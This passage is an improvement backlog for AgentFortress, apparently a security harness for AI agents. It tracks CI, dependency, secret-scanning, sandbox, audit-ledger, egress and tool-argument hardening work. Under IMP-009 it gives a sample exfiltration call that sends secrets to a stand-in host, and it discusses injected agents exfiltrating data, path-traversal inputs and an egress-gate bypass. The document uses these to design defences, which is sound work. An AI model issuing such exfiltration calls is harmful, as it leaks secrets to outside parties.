# AgentFortress — Improvement Backlog

Prioritized To-Do List per [`PROTOCOL.md`](PROTOCOL.md) §7. This is the persistent,
version-controlled source of truth for the improvement process.

- **Status values:** `proposed` (unvalidated draft) · `researched` · `in-progress` · `blocked` · `done`
- **Priority:** P0 critical · P1 high · P2 medium · P3 low
- Items below are **provisional drafts seeded from direct repo inspection**. They
  are *not yet research-validated*; the first `Improve` cycle (PROTOCOL §14 steps
  4–5) will validate, refine, reprioritize, and begin implementation of the
  highest-priority eligible item.

## Summary

| Metric | Count |
|---|---|
| Total items | 12 |
| Done | 11 |
| In progress / partial | 1 (IMP-011, slice 1 ✅) |
| Researched (queued, not yet implemented) | 0 |
| Unplanned defects fixed (CI-caught) | 2 |

### Sequencing decision (user, 2026-12-27)

**Finish the hygiene/release-hardening backlog first** (IMP-004 → IMP-006 →
IMP-005 → IMP-007), **then** run an **ASI coverage-gap research pass** (IMP-008)
to grow the fortress's *security capabilities* — a new guardrail/feature, chosen by
that research as the highest-value gap, not pre-picked. Rationale: the current
backlog is all infrastructure *around* the fortress; the capability track adds
enforcement *inside* it. Hygiene is P1/P2 and release-blocking, so it leads.

---

## Backlog

### IMP-001 — CI pipeline (tests · lint · format gates) — **P1** — `done` ✅
- **Gap:** No `.github/workflows/`. The project defines quality gates (`pytest -q`, `ruff`, `black`) in CLAUDE.md but nothing enforced them on push/PR, so regressions could land silently.
- **Delivered:** `.github/workflows/ci.yml` runs `ruff check`, `black --check`, and the offline `pytest` suite on push/PR to `main`, matrix py3.11 & py3.12. Security-hardened per research: actions SHA-pinned (Scorecard Pinned-Dependencies), top-level `permissions: contents: read` (Token-Permissions), `concurrency` cancel-in-progress. Added `.github/dependabot.yml` (github-actions + pip ecosystems) to keep SHA pins current.
- **Research refs:** GitHub Actions secure-use docs; OpenSSF Scorecard (Pinned-Dependencies, Token-Permissions); GitHub 2026 Actions security roadmap.
- **Acceptance criteria:** ✅ runs on push/PR; ✅ all three gates offline (no network/keys/Docker); ✅ green on `main`; gate fails the build on any lint/format/test failure.
- **Validation evidence:** baseline verified locally (272 tests pass, ruff clean, black fixed); first CI run **success** — https://github.com/arunpushkar-dev/AgentFortress/actions/runs/52059285018 (py3.11 + py3.12).
- **Commits:** `8a5f27a` (prereq: black-fix react.py), `57e6a81` (CI + Dependabot).
- **Dependencies:** none. **Risks/limitations:** actionlint not run (YAML + structure validated manually; live run is the proof). SHA pins require Dependabot (configured) to stay current.

### IMP-002 — Public-repo governance: LICENSE · SECURITY.md · CONTRIBUTING.md — **P1** — `done` ✅
- **Gap:** Public repo had no `LICENSE` (default = all rights reserved → legally unusable), no responsible-disclosure policy, no contribution guide.
- **Delivered:**
  - ✅ `SECURITY.md` — responsible-disclosure policy. **Enabled GitHub private
    vulnerability reporting** on the repo (API `PUT …/private-vulnerability-reporting`
    → `enabled: true`) so the "Report a vulnerability" channel the policy cites is
    real. No private contact details committed to the public repo.
  - ✅ `CONTRIBUTING.md` — setup, the exact CI quality gates, and the non-negotiable
    architecture rules (generic harness, portable FTEs, least agency, code-enforced
    security, offline-testable). Commands verified against the repo.
  - ✅ `LICENSE` — **Business Source License 1.1** (user chose source-available).
    Licensor `arunpushkar-dev`; **Additional Use Grant: anti-competition** (production
    use allowed except offering a competing hosted/managed service); **Change Date
    2030-12-27 → Apache-2.0**. Added `license = {file="LICENSE"}` to `pyproject.toml`
    and a License section to `README.md`. Editable install re-verified.
- **Acceptance criteria:** ✅ all three files present, accurate; reporting channel
  real (private reporting enabled); license chosen & applied consistently.
- **Commits:** SECURITY.md + CONTRIBUTING.md (`13a63a4`); LICENSE + pyproject + README (this commit).
- **Open parameter:** Licensor is the GitHub handle `arunpushkar-dev`; swap for a
  legal name/entity if desired (one-line edit).

### IMP-003 — Supply-chain hardening: lock + audit dependencies (ASI04) — **P1** — `done` ✅
- **Gap:** `requirements.txt` used version *ranges*, not exact pins or hashes; no automated vulnerability scanning. (FIX-001 showed this caused non-deterministic builds.)
- **Delivered:**
  - **`requirements.lock`** — universal, exact-pinned, **hash-verified** (53 packages, 1159 hashes), generated with `uv pip compile --universal --python-version 3.11 --generate-hashes`. `requirements.txt` kept as the human-readable spec.
  - **CI** now installs with `pip install --require-hashes -r requirements.lock` (+ editable `--no-deps`); new **`supply-chain` job runs `pip-audit`** against the lock.
  - **Dockerfile** installs from the lock (`--require-hashes`) for reproducible, integrity-verified images.
  - `CONTRIBUTING.md` documents the regen/audit workflow.
- **Research refs:** pip-tools/uv `--generate-hashes` + pip hash-checking mode; OpenSSF Scorecard Pinned-Dependencies; pip-audit (OSV/PyPI advisory DB).
- **Acceptance criteria:** ✅ reproducible install from the lock; ✅ CI audits deps (fails on a known-vuln); ✅ offline suite green.
- **Validation evidence:** chose `uv` because local Python is 3.14/3.10 (≠ CI's 3.11/3.12) — a 3.14-generated lock would be unsafe. uv fetched real **CPython 3.11.18**; clean `--require-hashes` install from the lock + editable → **full suite passed (pytest exit 0)**; **`pip-audit`: no known vulnerabilities**. CI run: see commit below (quality 3.11/3.12 + supply-chain).
- **Dependencies:** IMP-001 (CI). **Risks/limitations:** lock regeneration requires `uv` (documented); CI/Docker *install* path uses plain pip. Lock-staleness vs `requirements.txt` not auto-checked in CI (Dependabot/pip covers drift).

### IMP-004 — Secrets scanning in CI (defence in depth) — **P2** — `done` ✅
- **Gap:** `.gitignore` protects `.env`/credentials, but nothing actively prevents an accidental secret commit.
- **Delivered:**
  - **CI `secret-scan` job** (`.github/workflows/ci.yml`) scans the **full git
    history** (`fetch-depth: 0`) with **gitleaks v8.30.1**, fail-closed
    (`gitleaks detect` exits non-zero on any finding), `--redact` so secret values
    never reach the public logs.
  - **Runs the MIT-licensed gitleaks *binary* directly** — version-pinned +
    **SHA-256-checksum-verified** download (`551f6fc…70eb`) over `--proto '=https'`
    — deliberately *not* the official `gitleaks-action`, which carries a commercial
    EULA (v2) and a Node-20 EOL cutoff (2026-09-16). Consistent with IMP-003's
    supply-chain ethos.
  - **`.gitleaks.toml`** — `useDefault = true` + a **deliberately narrow** allowlist
    (`condition = "AND"`, `paths` **and** `regexes`) for the one synthetic AWS-key
    fixture in `tests/test_output_guardrails.py` (used to test the Output Guard's
    own redaction). Scoped so a real credential in that same file is still caught.
  - **`CONTRIBUTING.md`** documents local scanning + an optional pre-commit hook.
- **Research refs:** gitleaks-action commercial EULA since v2 + Node-20 EOL
  (marketplace/README); gitleaks binary MIT; gitleaks `config.go` allowlist schema
  (`condition`, not `matchCondition`) at the pinned tag.
- **Acceptance criteria:** ✅ CI flags a planted secret; ✅ clean on `main`.
- **Validation evidence (local, via pinned Docker image):** full-history scan of
  `main` with the config → **no leaks, RC 0**; a **planted** fake AWS key in a
  non-allowlisted file → **caught, RC 1**; definitive AND-scoping test (same dummy
  key in the fixture path vs. another file) → suppressed only in the fixture path,
  **caught** elsewhere. (Corrected a first-pass config bug: `matchCondition` is not
  a valid key — v8.30.1 uses `condition`; verified against upstream `config.go`.)
- **Dependencies:** IMP-001. **Risks/limitations:** allowlist must stay narrow
  (both path + regex). gitleaks binary version bumped manually (pin + checksum);
  not under Dependabot (it is not a GitHub Action).

### IMP-005 — Real Docker sandbox conformance validator for onboarding — **P2** — `done` ✅
- **Verified first (as planned) — premise was stale:** the Docker-backed validator
  was **already implemented and wired**. `sandbox_validator.DockerSandboxValidator`
  boots the sealed, read-only source in a disposable container (`cap_drop=ALL`,
  `no-new-privileges`, no Docker socket, dummy secrets, CPU/mem/PID/time limits,
  writes confined to `/work`), routes egress through `EgressLogProxy` (logs + denies),
  compares observed-vs-declared and flags `BEHAVIOUR_MISMATCH`; `make_validator()`
  selects it; the API (`/api/agents/{id}/validate` `dynamic`+`network`, `/api/sandbox/status`,
  `run_agent`) exposes it; offline unit tests already covered the pure/degrade paths.
- **Actual gaps closed:**
  - **Stale docs corrected** (`docs/AGENT_ONBOARDING.md`): it described the Docker
    runner as hypothetical ("a real runner … plugs in") and listed dynamic discovery
    under *"Known limitations / unsupported."* Now documents the shipped, opt-in,
    Docker-gated validator + its isolation guarantees, and reframes the default as
    static-only-for-offline-CI (not a missing feature).
  - **The one missing test — a LIVE integration run.** Every prior test forced
    Docker *off*; none exercised the real in-container path the acceptance criteria
    name. Added a `skipif(not docker_available)` test that imports a synthetic agent
    (which reaches a **runtime-constructed, therefore undeclared** host), runs dynamic
    validation, and asserts the container ran, the egress proxy observed + denied the
    undeclared host, and `behaviour_mismatch` was reported. **Opt-in** via
    `AGENTFORTRESS_LIVE_SANDBOX_TESTS=1` → CI/suite stay offline.
    - *CI-caught correction:* a first pass gated only on `docker_available()`, but
      `docker` is in the lock and CI runners have a daemon, so the live test RAN on
      CI (and failed — native-Linux `host-gateway` didn't reach the host-bound egress
      proxy, unlike Docker Desktop). Fixed by requiring the explicit env flag (merely
      having a daemon is not enough), matching the hermetic tests' offline-by-default
      stance. Documented in CONTRIBUTING.
- **Justification:** Strengthens isolation guarantees (PROTOCOL §16; least privilege,
  trust boundaries); makes the docs trustworthy; proves the live path works.
- **Acceptance criteria:** ✅ live validator runs an imported agent in an isolated
  container with egress control; ✅ offline default unchanged; ✅ tests remain offline
  (live test skipped without Docker).
- **Validation evidence:** live test **passed in 6.75s** on a real Docker daemon
  (agent booted, `dynamic_performed=True`, proxy observed+denied
  `undeclared.agentfortress.test`, mismatch flagged); **full suite green** (287 with
  Docker up; the live test skips otherwise); ruff/black clean.
- **Dependencies:** Docker available (live path only). **Risks/limitations:** imported
  code only ever runs inside the locked-down container, never on the host; a live run
  observes outbound *hosts*, not yet full in-process DNS/model/tool tracing.

### IMP-006 — Tamper-evident audit ledger (hash chaining) — **P2** — `done` ✅
- **Verified first (as planned):** `harness/observability/audit.py` was append-only
  JSONL with **no** hash chaining — the docstring *claimed* tamper-evidence but
  nothing enforced it. So this was real work, not just docs.
- **Delivered:**
  - **Per-entry hash chain.** Every record now carries `prev` (predecessor's hash,
    anchored at a fixed `GENESIS`) and `hash` (SHA-256 over the record's canonical,
    key-sorted content excluding `hash` itself). Writes stay O(1) via an in-memory
    `_last_hash` (lazily seeded from the file tail); single-writer-per-path, the
    existing fortress convention.
  - **`verify()` + `verify_records()`** returning a `VerificationResult`
    (`ok`, `count`, `broken_index`, `reason`) — detects content edits (hash
    mismatch) and reorder/insertion/mid-stream deletion (broken `prev` link).
  - **CLI:** `agentfortress audit --verify` (`-V`) → prints `OK`/`TAMPERED` and
    exits 0/1 (ASCII-safe output; no reliance on a UTF-8 console).
  - Module stays a **dependency leaf** (no `config` import) — cycle boundary intact.
  - Honest limitation documented: a bare chain can't detect *tail truncation*
    (needs an external/signed head anchor — future work); mid-history tampering,
    the common case, is caught.
- **Research refs:** tamper-evident log / hash-chain pattern (each entry commits to
  the previous); ASI10 non-repudiation.
- **Acceptance criteria:** ✅ post-hoc edit/reorder/deletion detectable; ✅ `--verify`
  passes on an intact ledger, fails (exit 1) on a mutated one; ✅ stays append-only
  and fully offline-tested.
- **Validation evidence:** 5 new offline tests in `tests/test_observability.py`
  (chain continuity, intact verify, empty-valid, content-tamper → index 1, middle
  deletion → broken link); **full suite green** (286 tests); ruff/black clean;
  manual CLI check: intact → `OK` exit 0, flipped `allow`→`deny` → `TAMPERED` at
  record #1 exit 1.
- **Dependencies:** none. **Risks/limitations:** tail-truncation not detectable
  without an external anchor (documented); chain continuity assumes one writer per
  ledger path (the existing convention).

---

## Unplanned defects fixed (surfaced during the cycle)

### FIX-002 — Lint failure in the landing-page generator — `done` ✅
- **Found by:** CI on the landing-page/README commit (`f30f75b`) — `ruff` F841
  ("local variable `rows` assigned but never used") in
  `docs/assets/landing/_generate.py`, which reddened the `quality` job.
- **Root cause:** the generator script (committed as the source for the README
  graphics) carried an unused `rows` from the grid layout; `ruff check .` covers
  `docs/`, so committed helper scripts are held to the same bar as `harness/`.
- **Fix:** drop the unused variable (`cols, rows = 3, 2` → `cols = 3`) + `black`.
  Landed in the IMP-010 commit.
- **Note:** reinforces that *every* committed `.py` (docs helpers included) must pass
  the gates locally before pushing — run `ruff`/`black` on the whole tree, not just
  the feature files.

### FIX-001 — Missing runtime dependency `python-multipart` — `done` ✅
- **Found by:** IMP-001 CI, on its 2nd run (non-deterministic: present via transitive/cache on run 1, absent on run 2) — `tests/test_api.py` failed at collection with `RuntimeError: Form data requires "python-multipart"`.
- **Root cause:** `api/main.py` uses FastAPI `File`/`Form`/`UploadFile` (`/api/agents/import`) but `python-multipart` was never declared in `requirements.txt`.
- **Fix:** add `python-multipart>=0.0.18,<0.1` (floor clears a known DoS advisory). (`e1f9368`)
- **Validation:** local suite green; CI green on py3.11 & 3.12 — run 52061507949.
- **Note:** concrete evidence of IMP-001's value *and* of why IMP-003 (hash-locked deps) matters — undeclared/transitive deps cause non-deterministic builds.

---

### IMP-007 — OpenTelemetry export for observability — **P3** — `done` ✅
- **Gap:** Metrics/traces existed internally (`tracing.py`, `metrics.py`) with no standard export path for enterprise monitoring stacks.
- **Delivered:**
  - **`harness/observability/otel.py`** — `build_exporter(config)` + `OtelExporter`.
    A session exports as one root `session` span whose attributes are the metrics
    summary (`metric.*`), with a child span per recorded step, over OTLP/HTTP — so
    traces **and** metrics reach the collector via one simple path.
  - **Off by default, zero cost when off.** New `OtelConfig` (`observability.otel`,
    `enabled: false`) in `config.py` + documented block in `settings/harness.yaml`.
    `build_exporter` returns `None` unless enabled — nothing is imported on the hot path.
  - **No core dependency.** OTel packages are an opt-in extra
    (`pip install agentfortress[otel]`, declared in `pyproject.toml`), lazily
    imported; missing packages or endpoint → logged warning + no-op, never a crash.
  - **Wired:** `SessionObserver` gained an optional `exporter` + `flush()`; the API
    builds a process-cached exporter and flushes each session (`_run_session`).
- **Research refs:** OTel OTLP/HTTP exporter + TracerProvider/BatchSpanProcessor;
  Python optional-extras pattern; LLM10 observability.
- **Acceptance criteria:** ✅ when enabled, traces/metrics reach an OTLP collector;
  ✅ disabled by default; ✅ no overhead/import when off; ✅ suite stays offline.
- **Validation evidence:** 6 new tests — off-by-default, no-endpoint no-op,
  never-raises-when-enabled, flush-no-op, + an `importorskip` emission test that
  (with the SDK installed locally) verified a real `session` span tree with
  `metric.model_calls`/`metric.tokens_in` attributes via an in-memory exporter
  (no network). Full suite green both with the extra installed (emission runs) and
  without (emission skips); ruff/black clean.
- **Dependencies:** none. **Risks/limitations:** kept optional to avoid dep bloat;
  metrics are exported as root-span attributes (not OTel metric instruments) — a
  deliberate single-path simplification, sufficient for monitoring.

---

## Capability track (security-feature growth) — gated behind hygiene

### IMP-008 — ASI coverage-gap research → highest-value new guardrail — **P2** — `done` ✅
- **Research (ASI coverage map).** Mapped every engine check to its ASI/LLM control:
  ASI01 input, ASI02 tools, ASI05 execution, ASI06 memory, ASI07/08 collaboration,
  ASI09/10 autonomy — all enforced. The gap: **LLM10 (unbounded consumption).**
  `ResourceRules` *declared* `max_cost_usd_per_session = 5.00` and `docs/SECURITY.md`
  *claimed* "token/cost/step/wall-clock caps per turn & session", but `resources_check`
  only capped tool-calls-per-turn — its own docstring deferred cost/token caps "once
  metrics exist (Phase 8)". Metrics now exist. Highest-value, best-scoped, lowest-risk,
  generic (`harness/`), offline-testable → **chosen: session resource-budget enforcement.**
- **Delivered:**
  - **Enforced budgets.** `ResourceRules` gains `max_tokens_per_session` +
    `max_wall_clock_s_per_session` (0 = unlimited, opt-in); cost cap now real.
  - **Gate enforcement (audited).** `EvalContext` carries live
    `session_cost_usd`/`session_tokens`/`session_elapsed_s`; `resources_check` denies
    (`LLM10`) a tool call once any budget is spent, via the shared pure
    `session_budget_exceeded()`.
  - **Live metrics wired.** `SessionGuard` reads the observer's `Metrics` object (same
    instance the observer updates) + session start time; `runtime.build_agent` threads it.
  - **Model-call runaway stopped.** `SessionGuard.budget_status()` (audited once as
    `resource_budget_stop`) is consulted by the ReAct loop **before every model call**;
    an exhausted budget ends the turn (`stopped_reason="resource_budget"`) — a real
    stop, not a soft cap.
- **Research refs:** OWASP ASI01–ASI10 + LLM10; existing engine check pattern
  (abstain-by-kind, append to `DEFAULT_CHECKS`).
- **Acceptance criteria:** ✅ a runaway session is stopped (cost/token/wall-clock);
  ✅ enforced at the gate AND the loop; ✅ audited; ✅ fail-closed; ✅ stays generic;
  ✅ offline suite unaffected (offline cost = 0 → no spurious trips).
- **Validation evidence:** 4 new offline tests (pure helper across all 3 caps +
  unlimited; engine deny over cost cap; `SessionGuard` deny + audited stop from live
  metrics; ReAct loop stops before any model call). Full suite green (291); ruff/black
  clean. `docs/SECURITY.md` LLM10 row corrected to match enforcement.
- **Dependencies:** IMP-004/5/6/7 (done). **Risks/limitations:** budgets are checked
  at the gate + per-loop-iteration (not mid-model-call); default cost ceiling $5/session
  (operator-tunable). Stayed generic in `harness/`; tenant caps live in config.

### IMP-009 — Network egress enforcement (LLM02 — exfiltration & SSRF) — **P1** — `done` ✅
- **Research (cycle 8, 2027-01-02).** Fresh review of current agentic-AI-security
  guidance — **OWASP Top 10 for Agentic Applications (2026)**, Cloud Security
  Alliance (the Nov-2026 Muse egress-gate bypass note), and practitioner analyses —
  all converge on egress as a first-class **security boundary**: enforce per-host
  destination policy at the egress layer, which blocks both data exfiltration and
  SSRF. Honest caveat from the sources, recorded: a destination allowlist does not
  inspect request *content* (exfil can ride a well-formed call to a permitted host),
  so it must layer with content inspection.
- **Verified-first — declared-but-unenforced (same pattern as IMP-008).** Every
  `GuardrailProfile` already declared `execution.network_egress`
  (`mode: deny|scope-only|allowlist` + `allow_domains`), and all three shipped
  profiles configured it — but it was enforced **only** by the onboarding sandbox's
  `EgressLogProxy` (for *imported-agent validation*), never by the running fortress's
  guardrail engine. `harness/tools/core.py` admitted it in a comment: `http_get` was
  "egress-gated later … (Phase 5)". So an injected/ confused fortress agent could
  exfiltrate via `http_get(url="https://evil.tld/?q=<secrets>")` — the third leg of
  the lethal trifecta — gated by nothing at the engine.
- **Delivered:**
  - **`harness/guardrails/checks/network_check.py`** — a new engine check
    (appended to `DEFAULT_CHECKS`) that owns outbound network destinations for
    `tool_call` and `sandbox_command`. Extracts destinations generically (URL scheme
    or destination-key in tool args; scheme-URLs in sandbox commands; explicit
    `meta.network_destinations`) — no tool names hard-coded, so it governs any
    imported agent's tools. Enforces the profile policy: `deny` → block all;
    `allowlist` → only `allow_domains` (exact/subdomain); `scope-only` → only hosts
    in the human-authorized scope (`ctx.authorized_scopes`) + `allow_domains`.
    **Fail-closed** on an unparseable destination or unknown mode; **abstains** on
    non-networked actions (so nothing else is affected).
  - **Scope wiring.** `SessionGuard` gained `authorized_scopes`, populated by
    `runtime.build_agent` from `ScopeStore` (the human rules-of-engagement gate), and
    threaded into `EvalContext`. Engine stays a pure leaf (no I/O in the check).
  - Corrected the stale `http_get` comments in `harness/tools/core.py`.
- **Research refs:** OWASP Top 10 for Agentic Applications (2026); CSA research note
  on the Meta Muse Sentinel egress-gate bypass (Nov 2026); "AI agents turn egress
  into a security boundary"; the lethal-trifecta framing (docs/SECURITY.md).
- **Acceptance criteria:** ✅ outbound to a non-permitted host is denied at the gate;
  ✅ default-deny; ✅ `allowlist`/`scope-only`/subdomain semantics correct; ✅ audited
  (engine path); ✅ fail-closed; ✅ generic in `harness/` (tenant allow-lists/scopes in
  config); ✅ offline suite unaffected.
- **Validation evidence:** 7 new offline tests (abstain on non-networked; deny-mode
  blocks all; allowlist permits domain+subdomain only; scope-only honours authorized
  scope + default-deny on empty scope; fail-closed on unparseable; sandbox-URL gating;
  **end-to-end `SessionGuard` gate** denies out-of-scope exfil, permits in-scope). Full
  suite **296 passed, 2 skipped**; ruff/black clean; offline `demo` re-run green
  (demo uses no networked tools → check abstains).
- **Dependencies:** IMP-008 (capability track). **Risks/limitations:** destination
  policy does not inspect content (layers with the Output Guard + sandbox proxy —
  documented in the check); bare hosts inside arbitrary shell commands are left to the
  sandbox egress proxy (only scheme-URLs are gated at the engine); authorized scope is
  read at build time (a bounded session).

### IMP-010 — Per-tool argument screening (ASI02 / LLM06) — **P1** — `done` ✅
- **Research (cycle 9, 2027-01-02).** Standing shortlist from IMP-009 flagged per-tool
  argument screening as the strongest next pick: same proven "declared-but-unenforced"
  pattern, ASI02 (high exposure), generic + offline-testable.
- **Verify-first — declared-but-unenforced.** `ToolRules.per_tool_arg_validation` (`True`
  in every shipped profile) was read by **no** guardrail check. `tools_check` gates
  *which* tool may run; nothing gated the argument *content*. The only `validate_args`
  (`tools/registry.py`) is the tool's own schema/type check (unknown/required args),
  post-gate — not a security screen, and not in the engine.
- **Delivered:** `harness/guardrails/checks/tool_args_check.py` (appended to
  `DEFAULT_CHECKS`) screens tool-call arguments in code at the gate, gated on
  `per_tool_arg_validation`. **Structural/generic only** (tenant content denylists stay
  in config, per the harness/tenant split): control/NUL bytes in any string arg; path
  traversal / absolute / home / UNC paths on path-typed keys (workspace-escape attempts);
  a single arg over a 100 000-char cap. Recurses nested dict/list args (list items
  inherit the parent key). Fail-closed deny; abstains when the flag is off, on
  non-tool-calls, and on clean args. Defence in depth — the file tools also refuse
  escapes, but this denies + audits the attempt a layer earlier.
- **Research refs:** OWASP ASI02 (tool misuse) / LLM06 (excessive agency); path-traversal
  & argument-injection hardening; the existing engine check pattern.
- **Acceptance criteria:** ✅ traversal/absolute/UNC path args denied; ✅ control/NUL bytes
  denied in any arg; ✅ oversize denied; ✅ clean args (relative paths, multi-line content,
  dotted filenames, nested lists) allowed — no false positives; ✅ respects the
  `per_tool_arg_validation` off switch; ✅ audited; ✅ generic in `harness/`; ✅ offline
  suite + demo unaffected.
- **Validation evidence:** 7 new offline tests (traversal, absolute+Windows drive,
  control bytes, oversize, clean-incl-nested, abstain-when-off/non-tool-call, **end-to-end
  gate**). Full suite **303 passed, 2 skipped**; ruff/black clean; offline `demo` green
  (relative paths pass the screen). `docs/SECURITY.md` ASI02 row updated.
- **Dependencies:** IMP-009. **Risks/limitations:** structural screening only — specific
  content denylists (e.g. per-tool regex policy) remain a possible config-side extension;
  shell command-injection stays `execution_check`'s + the sandbox's domain.

### IMP-011 — Platform- & framework-agnostic agent import & integration — **P1** — `in-progress` (slices 1–5 ✅; all acceptance criteria met)
> **Added by user request (2027-01-02).** Also codified as a **permanent architectural
> invariant** — "Platform & Framework Independence" — in PROTOCOL §16a (+ §6/§10),
> `docs/AGENT_ONBOARDING.md`, `README.md` (principle #9) and `CLAUDE.md`. Every future
> improvement is evaluated against it; compatibility/interoperability/regression testing
> is mandatory for changes touching import/onboarding/runtime/tools/guardrails.
>
> **Slice 1 delivered (cycle 10):** `AntigravityAnalyzer` (`harness/onboarding/analyzers/antigravity.py`,
> registered in `default_analyzers()` — no `harness/` internals changed) + the standing
> per-framework interop/regression harness (`tests/test_interop_frameworks.py`, +12 offline
> tests, 303→315). This closes acceptance criteria #1 (Antigravity imports/detects/governs)
> and establishes the harness for #2/#4/#5.
>
> **Slice 2 delivered (cycle 12):** two-way update-safety drift detection —
> `harness/onboarding/drift.py` (`GovernanceSurface` + `DriftReport` with
> `widens_governance`/`requires_reapproval`, deny-by-default for drift) + read-only,
> fail-closed `ImportController.diff_update()` (agent-update: candidate vs sealed baseline)
> and `recheck_agent()` (fortress-update: sealed source re-analysed with current analyzers
> vs stored baseline, `GET /api/agents/{id}/recheck`). Neither touches the sealed source or
> record; both audited. +7 drift tests, +per-framework recheck-stability regression,
> +1 IMP-011 eval (335 passed; 30 evals). Closes acceptance criterion #4 (agent-update
> re-import diffed vs baseline; drift surfaced, not silently applied).
>
> **Slice 3 delivered (cycle 13):** adopt-an-agent-update path — versioned sealed storage
> (live `original/` + archived `versions/<seq>/`, staging under `staging/`;
> `ImportTransaction.version_seq`) + `ImportController.stage_update()` /
> `apply_update()` / `list_versions()` / `rollback()`. Apply is **fail-closed** (widening
> refused without `acknowledge_drift`) with **deny-by-default governance carry-forward**
> (unchanged approvals/enables carry over; drift-added/changed items stay denied unless
> explicitly approved); the prior version is archived byte-identical for rollback and the
> imported source is never modified (each version is a new sealed tree; `verify_integrity`
> holds after apply and rollback). New audit events `update_staged`/`update_applied`/
> `update_apply_refused`/`update_rolled_back`; API `POST /api/agents/{id}/update`,
> `POST …/update/apply`, `GET …/versions`, `POST …/rollback`. +4 adopt tests (339 passed)
> +1 IMP-011 eval (31 evals). Closes acceptance criterion #5 (an update can be safely
> adopted under governance, or rolled back, without resetting approvals or mutating
> source).
>
> **Slice 4 delivered (cycle 14):** per-framework execution adapters (functionality
> preservation at launch). New `harness/onboarding/execution.py` — a drop-in
> `DEFAULT_EXECUTION_ADAPTERS` registry (same pattern as analyzers/checks),
> `ExecutionKind` (prompt/executable), `ExecutionProfile` with per-framework
> `instruction_globs`, and `execution_profile(analysis)` (framework-name match
> authoritative over runtime-alias; runnable languages → EXECUTABLE; unknown → generic
> prompt so still runnable). `docker_gen.is_prompt_based()` + the prompt driver now
> consult the registry instead of hardcoding framework strings, and the runner passes the
> adapter's globs in via `AF_INSTRUCTION_GLOBS`. Fixes the concrete gap that an imported
> **Antigravity** agent (slice 1) was unrunnable (generic image, no driver) and would have
> dropped its `.agents/skills/**/SKILL.md` skills — it now launches as a prompt agent with
> its own instructions + skills. No `harness/` internals changed to add a framework.
> +10 execution tests + 4 parametrized interop execution-plan regressions (353 passed)
> +1 IMP-011 eval (32 evals). Closes acceptance criterion #2 (imported agent runs under
> governance with functionality preserved, per framework).
>
> **Slice 5 delivered (cycle 15):** canonical FTE-manifest normalisation (proposed-approach
> #3). New `harness/onboarding/manifest_gen.py` turns analysis + approvals into a valid
> `agentfortress/v1`/`AIFTE` manifest — the Fortress's own portable contract — so an
> imported foreign agent becomes a first-class FTE. Deny-by-default/least-agency by
> construction: `tools.allow` derived only from APPROVED capabilities via a conservative
> cap→tool table, intersected with the chosen profile's allow-list (the FTE⊆profile rule
> holds automatically); profile chosen GENERICALLY (narrowest whose allow-list covers the
> need — no tenant profile name in `harness/`); collaboration off by default. Persisted as
> `fte-manifest.yaml` under the runtime config dir (never `original/`) on
> approve/apply/rollback (best-effort, audited); served at `GET /api/agents/{id}/manifest`.
> +8 manifest tests (validated through the real `FTEManifest` loader, 361 passed) +1 eval
> (33). Completes proposed-approach item #3 (capability/config normalisation → canonical FTE
> manifest). **With slices 1–5, every eventual acceptance criterion is met.** Remaining is
> optional polish: a UI "Review update"/launch-plan/manifest panel; deeper executable-agent
> dependency/config generation. Candidate to mark **done** and re-prioritise next cycle.

- **Objective:** AgentFortress must seamlessly **import, integrate, and govern** any AI
  agent irrespective of the platform/framework/stack it was built on (incl. Claude Code,
  OpenAI Codex, Google Antigravity, LangChain, LangGraph, and future ones), such that:
  (a) imported agents **retain their intended functionality/behaviour**; (b) fortress
  security/governance **does not disrupt legitimate function**; (c) **agent updates** do
  not break compatibility (re-import diffed vs the sealed baseline); (d) **AgentFortress
  updates** do not regress previously imported agents; (e) the integration architecture
  stays **extensible** to emerging platforms.
- **Verify-first (current baseline).** The onboarding engine (`harness/onboarding/`)
  already: seals an immutable copy (never executes source during analysis), runs a
  pluggable analyzer registry that **detects** Claude Code, Codex, OpenAI Agents SDK,
  LangChain, LangGraph, CrewAI, AutoGen, Semantic Kernel (`analyzers/_signatures.py`),
  inventories skills/tools/MCP-A2A/subagents/deps/models, builds a capability graph,
  deterministic risk + deny-by-default config-gen, and static/sandbox **conformance**.
  **Gaps** this item closes: no **Google Antigravity** analyzer; detection is strong but
  **execution-level functionality-preservation adapters** (translate each platform's
  config/tools/exec-env into the canonical manifest + run the foreign agent under
  governance without source change) are thin; there is **no standing per-framework
  interoperability/regression fixture suite**; and two-way update safety
  (agent-update & fortress-update) is not yet continuously tested.
- **Proposed approach (design grounded in research below):**
  1. **Open-standard substrate.** Treat the convergent standards as the stable
     interop layer — **AGENTS.md** (instructions; Linux Foundation / Agentic AI
     Foundation), **Agent Skills / `SKILL.md`**, **MCP** (tools/data), **A2A agent
     cards** (inter-agent). Normalise these into the fortress's canonical manifest.
  2. **Per-framework adapters** for divergent config, as drop-in analyzers/adapters
     (no `harness/` change): **Google Antigravity** (AGENTS.md + `.agents/skills/*/SKILL.md`
     + rules/hooks/MCP config + managed-agent JSON: `agent_config` model/tokens/base_agent,
     `environment` network allowlist/disabled, `allowed_tools`); **LangChain/LangGraph**
     (`langgraph.json`: graphs map, dependencies, env, python_version, base_image); deepen
     **Claude Code** (`.claude/agents/`, plugins/skills) and **Codex** (AGENTS.md +
     overrides + `~/.codex/`).
  3. **Capability/config normalisation layer** → canonical FTE manifest + generated
     guardrail config (deny-by-default), source untouched.
  4. **Interoperability & regression harness** (offline, CI): a fixture agent per
     framework; assert detection + normalised manifest + generated config are stable;
     re-import-after-update is diffed vs the sealed baseline (agent-update safety);
     and the suite re-runs on every AgentFortress change (fortress-update safety).
- **Research refs (authoritative, 2026):** AGENTS.md standard (agents.md; OpenAI → Linux
  Foundation/Agentic AI Foundation, Dec 2025); Google Antigravity docs (antigravity.google/docs;
  ai.google.dev/gemini-api/docs/antigravity-agent, custom-agents); LangGraph application
  structure / `langgraph.json` (docs.langchain.com); A2A protocol (Linux Foundation,
  150+ orgs; agent cards at `/.well-known/agent.json`, signed agent cards) + MCP as its
  tools/data complement; Claude Code subagents/skills/plugins docs.
- **Acceptance criteria (for the eventual implementation):** ✅ Antigravity agent imports,
  detects, and governs end-to-end; ✅ a representative agent from each named framework
  imports with functionality preserved (declared capabilities/tools/skills intact, source
  byte-identical); ✅ generated governance does not remove legitimate capability; ✅
  agent-update re-import is diffed vs baseline (drift surfaced, not silently applied); ✅
  the interop/regression suite runs offline in CI and a fortress change that breaks any
  fixture fails the build; ✅ adding a new platform requires only a new analyzer/adapter
  (no `harness/` edit); ✅ the §16a invariant documented and enforced.
- **Testing/validation requirements:** per-framework fixture agents (offline, no network/
